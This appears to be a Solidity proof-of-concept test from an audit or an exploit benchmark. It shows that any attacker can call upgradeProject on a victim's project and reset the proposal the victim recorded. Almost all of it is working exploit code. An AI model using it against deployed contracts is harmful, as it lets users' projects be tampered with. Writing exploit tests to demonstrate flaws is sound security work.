// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_146_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pid = _createVictimProjectViaSig(victim);

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal request not recorded");

        bool ok = _bypass(
            "anyoneCanUpgradeProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid)
        );
        assertTrue(ok, "upgradeProject bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project proposal data was not reset");
    }

    function _createVictimProjectViaSig(address victim) private returns (bytes32 pid) {
        pid = keccak256("L03-project");
        string memory base64RecParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, base64RecParam, serverURL, sig);
    }
}
